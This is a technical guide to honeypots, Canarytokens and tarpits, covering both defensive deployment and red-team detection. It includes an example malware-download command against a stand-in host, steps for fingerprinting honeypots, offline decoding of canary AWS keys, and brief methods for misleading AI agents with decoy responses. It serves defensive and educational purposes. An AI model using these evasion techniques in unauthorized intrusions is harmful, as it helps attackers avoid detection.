# Cyber Deception Engineering: Honeypots, Canarytokens & Red Team Detection

A comprehensive technical guide to **Cyber Deception**—covering how honeypots, tarpits, and Canarytokens work under the hood, how defenders deploy them to trap human adversaries and autonomous AI agents, and how penetration testers identify and avoid them during authorized engagements.

---

## Table of Contents

1. [What Is Cyber Deception?](#1-what-is-cyber-deception)
2. [Core Deception Technologies & Taxonomy](#2-core-deception-technologies--taxonomy)
3. [Under the Hood: Key Platforms & Tools](#3-under-the-hood-key-platforms--tools)
4. [Blue Team Playbook: Designing & Deploying Effective Traps](#4-blue-team-playbook-designing--deploying-effective-traps)
5. [Trapping Autonomous AI Agents](#5-trapping-autonomous-ai-agents)
6. [Red Team Perspective: Detecting Honeypots & Canarytokens](#6-red-team-perspective-detecting-honeypots--canarytokens)
7. [Practical Lab Setup: Isolated Cowrie Deployment](#7-practical-lab-setup-isolated-cowrie-deployment)
8. [Blue Team vs. Red Team Quick Reference Matrix](#8-blue-team-vs-red-team-quick-reference-matrix)

---

## 1. What Is Cyber Deception?

Traditional cybersecurity is inherently asymmetric in favor of the attacker: defenders must secure every endpoint, credential, and misconfiguration, whereas an attacker only needs to find **one** way in.

**Cyber Deception (Active Defense)** flips this asymmetry by planting realistic, high-value decoys—fake servers, fake credentials, fake files, and fake database records—across the environment.

### Why Deception Works
* **Near-Zero False Positives:** Legitimate users, automated CI/CD jobs, and business applications have no reason to SSH into a decoy server, open a hidden `passwords_backup.docx` file, or query a decoy AWS key. Any interaction is an immediate, high-fidelity indicator of compromise (IoC).
* **Early Intrusion Detection:** Traditional SIEM/EDR alerts often fire late in the kill chain (during ransomware encryption or mass exfiltration). Deception triggers during **early reconnaissance and credential harvesting**, cutting attacker dwell time from weeks to seconds.
* **Time & Resource Exhaustion:** Convincing decoys force attackers to burn hours enumerating fake filesystems, cracking salted decoy hashes, or chasing dead-end API routes while defenders gather intelligence on their TTPs (Tactics, Techniques, and Procedures).

---

## 2. Core Deception Technologies & Taxonomy

### 1. Honeypots (Decoy Systems & Services)
A honeypot is a decoy system or emulated service designed to attract, engage, and log attackers.

| Interaction Level | How It Works | Pros | Cons | Examples |
| :--- | :--- | :--- | :--- | :--- |
| **Low-Interaction** | Emulates only basic network banners, open ports, or protocol handshakes. | Very safe, minimal resource usage, easy to deploy at scale. | Easily fingerprinted by skilled attackers; captures limited behavioral data. | Honeyd, basic OpenCanary modules |
| **Medium-Interaction** | Simulates a realistic application/OS layer (e.g., fake shell commands like `ls`, `cat`, `wget`, fake filesystem) without exposing a real underlying OS. | Captures attacker commands, uploaded payloads, and TTPs safely. | Sophisticated attackers can spot emulation edge cases. | **Cowrie**, Dionaea, Conpot |
| **High-Interaction** | A real operating system and real applications running inside a tightly monitored, heavily isolated VM/network. | Virtually indistinguishable from production; captures zero-days and complex post-exploitation. | High maintenance; severe risk of attacker breakout/pivoting if misconfigured. | Custom hardened VMs, T-Pot with real containers |

### 2. Honeytokens / Canarytokens (Digital Tripwires)
Unlike a full server, a **honeytoken** (popularized as **Canarytokens**) is a lightweight, instrumented piece of data—an API key, document, URL, DNS hostname, or database row—that silently notifies defenders the exact moment someone touches, opens, or uses it.

### 3. Tarpits (Friction & Delay Traps)
A **tarpit** deliberately slows down network connections or authentication attempts to waste automated scanners' threads and time.
* Example: **Endlessh** is an SSH tarpit that accepts connections on port 22 and slowly sends an infinite, random SSH pre-authentication banner (1 line every 10 seconds), locking naive brute-forcers in a stalled state for hours.

### 4. Honeynets
A network of interconnected honeypots simulating an entire enterprise subnet (e.g., DMZ web server → internal jump host → decoy database) to study lateral movement.

---

## 3. Under the Hood: Key Platforms & Tools

### Cowrie (Medium-to-High Interaction SSH & Telnet Honeypot)
* **Repository:** `github.com/cowrie/cowrie`
* **How It Works:**
  * Listens on SSH (TCP 2222, typically port-forwarded from 22) and Telnet.
  * Accepts credentials based on configurable rules (`userdb.txt`)—allowing defenders to let attackers "succeed" after a few realistic failed attempts.
  * Drops the attacker into a **fake Python-emulated Linux filesystem** (`honeyfs` + a serialized filesystem tree). Commands like `ls`, `cd`, `cat`, `uname`, `ps`, `id`, `chmod`, and `wget` return realistic, scripted outputs rather than executing on the host kernel.
  * **Payload Capture:** When an attacker runs `wget http://evil.example/bot.sh` or uses `scp`/`sftp`, Cowrie downloads and saves the file into a quarantined downloads folder (hashed by SHA-256) without executing it on the host.
  * **Session Recording:** Every keystroke, command, and output is saved in structured JSON logs and TTY replay files (`playlog`), allowing defenders to watch the attacker's exact terminal session like a video.

### Canarytokens (`canarytokens.org` / Thinkst Canary)
* **How It Works:** Generates unique, traceable artifacts tied to a randomly generated token ID. When triggered, the backend captures the source IP, User-Agent, DNS resolver, timestamp, and request metadata, then dispatches an instant alert via Email, Slack, Teams, or Webhook.

| Token Type | Trigger Mechanism Under the Hood |
| :--- | :--- |
| **AWS API Key (`AKIA...`)** | A real, zero-privilege AWS IAM key monitored via AWS CloudTrail. Even a read-only check like `aws sts get-caller-identity` triggers an immediate alert with the caller's IP and User-Agent. |
| **Web Bug / URL Token** | A unique HTTP(S) URL. Triggered when an attacker curls, browses, or scrapes the link (often hidden in `.env`, HTML comments, `robots.txt`, or internal wikis). |
| **DNS Token** | A unique subdomain (e.g., `<token>.canarytokens.com`). Triggered by any DNS lookup (`nslookup`, `dig`, `ping`, SSRF payload, or command injection test like `nslookup <token>...`). |
| **Word / Excel Document** | Embeds an external XML relationship (`word/_rels/document.xml.rels`) pointing to a remote template/image URL. Opening the file in MS Office automatically fires an HTTP GET request. |
| **PDF Document** | Uses PDF `/OpenAction` or external `/URI` object references to trigger a DNS/HTTP callback when rendered by vulnerable/permissive PDF readers. |
| **Windows Folder (`desktop.ini`)** | Places a hidden `desktop.ini` file referencing a UNC icon path (`IconResource=\\<token>.<domain>\a.ico`). Merely browsing the directory in Windows Explorer triggers an automatic DNS/SMB lookup—without even opening a file. |
| **SQL / MySQL Dump Token** | Embeds a trigger or `LOAD_FILE` / view statement inside a decoy `.sql` backup that phones home if imported into a database. |
| **Cloned Website Token** | Injects an obfuscated JavaScript snippet into a legitimate web login page. If an attacker clones the page onto a phishing domain, the script detects `window.location.hostname` mismatch and fires an alert with the phishing domain's URL. |
| **WireGuard VPN Config** | Generates a realistic `.conf` file pointing to a monitored WireGuard endpoint; importing and activating the tunnel immediately logs the attacker's real IP. |

### Other Notable Deception Frameworks
* **OpenCanary (`thinkst/opencanary`):** Lightweight, multi-protocol low-interaction honeypot daemon supporting FTP, HTTP, HTTPS, SMB, RDP, MySQL, MSSQL, Redis, VNC, and SNMP.
* **T-Pot (`telekom-security/tpotce`):** An all-in-one Dockerized honeypot platform combining 20+ honeypots (Cowrie, Dionaea, Elasticpot, Suricata) with an ELK/Kibana analytics dashboard for threat intelligence.
* **Portspoof:** Responds to *all* 65,535 TCP ports as "open" with randomized service banners, turning fast Nmap scans (`-sV`) into hours-long garbage outputs.

---

## 4. Blue Team Playbook: Designing & Deploying Effective Traps

A poorly designed honeypot stands out like a neon sign. Effective cyber deception requires realism, strategic placement, and strict containment.

### 1. Strategic Placement (Put Lures Where Attackers Actually Look)
Don't dump a single file named `HACK_ME_PASSWORDS.txt` on the Desktop. Place believable breadcrumbs along natural post-exploitation paths:

* **Developer / Web Servers:**
  * Place Canary AWS keys or webhook URLs inside decoy `.env.bak`, `config.old.php`, or commented-out JavaScript source maps.
  * Add a decoy `/admin-backup/` or `/internal-api/` entry inside `robots.txt` or Swagger docs that points to a Web Bug token or an isolated web honeypot.
* **Linux Workstations & Jump Hosts:**
  * Seed `~/.bash_history` with a fake `ssh admin@10.x.x.50` command pointing to an internal Cowrie server.
  * Drop a Canary AWS key in `~/.aws/credentials` under a `[staging-backup]` profile, or a WireGuard Canary config in `~/vpn/`.
* **Windows & Active Directory Environments:**
  * Place a Windows Folder (`desktop.ini`) Canarytoken inside shared drives (e.g., `\\fileserver\Finance\2026_M&A_Archive\`).
  * Create a **Honey Kerberoastable Account**: a dummy AD user with a Service Principal Name (SPN) set, a long random password (impossible to crack), and zero real permissions. Any TGS request (`Event ID 4769`) targeting that SPN is a guaranteed Kerberoasting alert.
  * Inject decoy credentials into LSASS memory (using legitimate deception tools) or place a fake KeePass `.kdbx` alongside a decoy password hint.

### 2. Making Traps Believable
* **Match Naming Conventions:** If production hosts follow `prod-web-eu-01`, name your honeypot `stg-api-eu-02`—never `honeypot-01` or Cowrie's default `svr04`.
* **Customize Default Artifacts:** Change Cowrie's default hostname, `/etc/passwd` users, kernel version (`uname -a`), SSH banner, and filesystem timestamps so they match the rest of your infrastructure.
* **Use Custom Domains for Tokens:** Self-host Canarytokens (or configure a custom domain) instead of leaving obvious `*.canarytokens.com` hostnames in `.env` files, which experienced attackers immediately recognize.

### 3. Critical Containment & Safety Rules
Never let a defensive trap become an attack vector against your own network:

1. **Strict Network Segmentation:** Place honeypots in an isolated VLAN/DMZ with zero routing access to production networks, Active Directory, or management interfaces.
2. **Restrict Outbound Egress:** Block outbound traffic from the honeypot (or route it through a tightly controlled proxy) so a compromised high-interaction honeypot cannot be used to launch DDoS attacks, send spam, or pivot to third parties.
3. **Out-of-Band Logging:** Ship all honeypot logs immediately to a remote, append-only SIEM/syslog server. Never rely solely on local logs inside the honeypot.
4. **Never Reuse Real Credentials:** Decoy keys, passwords, and certificates must be 100% unique and completely decoupled from production IAM/SSO systems.

---

## 5. Trapping Autonomous AI Agents

With the rise of autonomous offensive AI frameworks (e.g., multi-agent platforms pairing LLMs with `nmap`, `ffuf`, `curl`, and Bash executors), cyber deception has become **even more effective**:

* **Blind Ingestion:** Autonomous agents automatically grep JS bundles, scrape `.env` files, follow links in `robots.txt`, and immediately run `aws sts get-caller-identity` on any `AKIA...` string they extract. A single AWS or URL Canarytoken placed in an exposed config catches an AI agent within seconds.
* **Context & Token Exhaustion:** Serving deeply nested fake directories, verbose fake OpenAPI specs, or slow tarpit responses forces autonomous agents to burn through their token budgets and hit turn limits without ever reaching real assets.
* **Indirect Prompt Injection Traps (Defensive Research):** While modern agent frameworks wrap tool outputs in untrusted-output boundaries, subtle decoy responses (e.g., misleading fake stack traces or fake "maintenance/moved to new endpoint" breadcrumbs) can redirect automated reconnaissance into monitored dead-ends.

---

## 6. Red Team Perspective: Detecting Honeypots & Canarytokens

During an authorized penetration test or Red Team engagement, accidentally triggering a Canarytoken blows your stealth immediately, and getting stuck inside a Cowrie shell wastes hours of engagement time. Always verify before you touch.

### A. Fingerprinting SSH / Shell Honeypots (e.g., Cowrie)

1. **Network & Port Scan Anomalies:**
   * **Too Many Open Ports:** If `nmap` reports 100+ or all 65,535 ports open with identical response patterns or bizarre banners, you are likely hitting **Portspoof** or a tarpit.
   * **Too-Easy Login:** If SSH accepts random/weak credentials (`root:123456` or almost *any* password) on a modern enterprise host, be immediately suspicious.
   * **Slow, Infinite Banners:** If `nc -nv <IP> 22` dribbles random lines every few seconds instead of returning `SSH-2.0-OpenSSH_...`, it is **Endlessh**.

2. **Shell & Emulation Inconsistencies (Once Inside):**
   * **Default Artifacts:** Check `hostname`, `cat /etc/passwd`, and `uname -a`. Uncustomized Cowrie instances famously leak defaults like hostname `svr04`, users `phil`/`richard`, or outdated Debian/Ubuntu kernel banners.
   * **Broken Obscure Flags & Binaries:** Emulated shells only implement common flags. Test obscure behavior:
     ```bash
     ls --invalid-flag-test
     cat /proc/self/status
     cat /proc/1/cgroup
     mount
     dmesg | head
     ```
     Real Linux kernels populate rich `/proc` trees, cgroups, and memory maps; emulated Python shells return empty outputs, generic `command not found`, or static canned text.
   * **Filesystem & Environment Quirks:**
     * Check timestamps (`ls -la /etc /var/log`): real servers have active, constantly updating logs (`/var/log/syslog`, `/var/log/auth.log`). Honeypots often have frozen dates or empty logs.
     * Check `uptime` vs. process start times (`ps aux`).
     * Try compiling or running a quick one-liner (`python3 -c "print(1+1)"`, `awk`, `perl`) or checking `/dev/` devices—medium-interaction honeypots rarely emulate real interpreters or device nodes accurately.
     * Create a file and inspect its inode/metadata with `stat`—emulated filesystems frequently return hardcoded or inconsistent inode numbers and block sizes.

### B. Spotting Canarytokens *Before* Triggering Them

> **Golden Rule:** Never blindly open looted documents, browse unfamiliar SMB folders in Windows Explorer, curl strange URLs, or test discovered AWS keys without passive inspection first.

#### 1. Inspecting AWS Access Keys (`AKIA...`) Offline
**Critical Mistake:** Running `aws sts get-caller-identity` to "check if a key is valid" **fires the Canarytoken alert immediately** via CloudTrail.

**Safe Offline Check:** Every AWS Access Key ID encodes the **12-digit AWS Account ID** directly inside the key string (via Base32 decoding of characters 5–14). You can decode the owning AWS Account ID **100% offline** with zero network requests:

```python
import base64, binascii

def get_aws_account_id(access_key_id: str) -> str:
    trimmed = access_key_id[4:]  # Strip 'AKIA' / 'ASIA'
    decoded = base64.b32decode(trimmed)
    # Extract the 40-bit integer shifted right by 7 bits
    account_num = (int.from_bytes(decoded[:6], byteorder='big') & 0x7fffffffff80) >> 7
    return f"{account_num:012d}"

print(get_aws_account_id("AKIAEXAMPLEKEY123456"))
```

* If the decoded Account ID does not match the client's known AWS accounts—or matches publicly documented Thinkst Canary AWS account IDs (e.g., `534261010715`, `171436882533`, `992382622183`, etc.)—**do not use the key**. It is a trap.

#### 2. Inspecting Looted Office Documents (`.docx`, `.xlsx`) Safely
Never double-click a looted Word/Excel file on a networked machine. Office Open XML files are just ZIP archives—inspect them passively on the CLI:

```bash
mkdir /tmp/inspect && unzip -q looted_doc.docx -d /tmp/inspect
grep -rnE "https?://|canarytokens|TargetMode=\"External\"|INCLUDEPICTURE" /tmp/inspect/
```
* Look inside `word/_rels/document.xml.rels` and `word/_rels/footer*.xml.rels`. Any `TargetMode="External"` URL pointing to a random subdomain or external image is a massive red flag.

#### 3. Inspecting Looted PDFs Safely
Inspect raw PDF objects offline before opening them in any viewer:

```bash
strings looted.pdf | grep -iE "/URI|/OpenAction|/AA|/Launch|http://|https://|canary"
```
* Tools like `pdfid.py` (Didier Stevens) instantly flag suspicious `/OpenAction`, `/AA`, `/URI`, and `/JavaScript` tags without rendering the document.

#### 4. Avoiding Windows Folder (`desktop.ini`) Traps
* Never browse sensitive looted SMB shares using the Windows File Explorer GUI right away.
* Enumerate shares via CLI (`smbclient`, `nxc`, PowerShell `Get-ChildItem -Force`, or `dir /a`) first. If you see a hidden `desktop.ini` file, inspect its contents passively:
  ```text
  [.ShellClassInfo]
  IconResource=\\a1b2c3d4.canarytokens.com\a.ico,0
  ```
  Seeing a remote UNC path in `IconResource` confirms a folder Canarytoken.

#### 5. Spotting URL, DNS & Active Directory Traps
* **URLs / `.env` / Configs:** Watch for `canarytokens.com`, `canarytokens.org`, `canarytokens.net`, `o3n.io`, or suspiciously random long hex subdomains (`3f8a9c12...<domain>`). Passively check WHOIS/CT logs rather than curling unknown endpoints directly.
* **Active Directory Honey Accounts:** Before Kerberoasting an SPN, inspect the account's attributes:
  * Never logged in (`lastLogon` / `lastLogonTimestamp` is null or years old) despite being in a high-value group.
  * Suspiciously enticing `description` fields (e.g., `"Legacy Backup Admin - TempPass123!"`).
  * `pwdLastSet` is ancient, yet no machines or services actually reference the SPN.

---

## 7. Practical Lab Setup: Isolated Cowrie Deployment

If you want to study attacker behavior safely in a local lab (never expose directly on a corporate production network without firewall segmentation):

```yaml
# docker-compose.yml (Lab / Local Testing Only)
services:
  cowrie:
    image: cowrie/cowrie:latest
    container_name: cowrie-honeypot
    restart: unless-stopped
    ports:
      - "127.0.0.1:2222:2222"   # Bind to loopback for local lab testing first
    volumes:
      - ./cowrie-var:/cowrie/cowrie-git/var
      - ./cowrie-etc:/cowrie/cowrie-git/etc
    read_only: false
    cap_drop:
      - ALL
    security_opt:
      - no-new-privileges:true
    networks:
      - isolated_honeypot_net

networks:
  isolated_honeypot_net:
    driver: bridge
    internal: true              # Blocks outbound egress from the container
```

### Testing Your Own Lab Setup
1. Start the container: `docker compose up -d`
2. Connect from another terminal: `ssh -p 2222 root@127.0.0.1`
3. Run typical attacker commands (`whoami`, `ls -la`, `cat /etc/passwd`, `uname -a`).
4. Inspect the captured structured logs on the host:
   ```bash
   tail -f ./cowrie-var/log/cowrie/cowrie.json | jq .
   ```

---

## 8. Blue Team vs. Red Team Quick Reference Matrix

| Vector | Blue Team Deployment Goal | Red Team Detection Check |
| :--- | :--- | :--- |
| **SSH / Shell** | Customize Cowrie hostname, users, and banners; isolate network and block egress. | Test `/proc/self/status`, `mount`, `dmesg`, `stat`, log timestamps, and default artifacts (`svr04`). |
| **AWS Keys** | Plant zero-priv Canary `AKIA` keys in `.env.bak` or `~/.aws/credentials`. | Decode the 12-digit AWS Account ID **offline** via Base32 before calling `sts:GetCallerIdentity`. |
| **Office / PDF Docs** | Embed external XML/URI Canarytokens in believable finance/IT backup files. | Never open in GUI; `unzip` DOCX and grep `_rels/*.rels` for `TargetMode="External"` or inspect PDF `/OpenAction`. |
| **Windows Shares** | Deploy `desktop.ini` UNC Canarytokens in high-value decoy folders. | Enumerate via CLI (`smbclient` / `dir /a`) and inspect hidden `desktop.ini` before opening Explorer. |
| **Active Directory** | Create unprivileged Kerberoastable honey accounts and monitor Event ID `4769`. | Check `lastLogonTimestamp`, `pwdLastSet`, and overly obvious `description` fields before requesting TGS tickets. |
| **Web / APIs** | Hide decoy URLs/endpoints in `robots.txt`, JS comments, or fake Swagger paths. | Passively inspect domains/subdomains for Canarytoken patterns and avoid blindly curling unverified external hooks. |
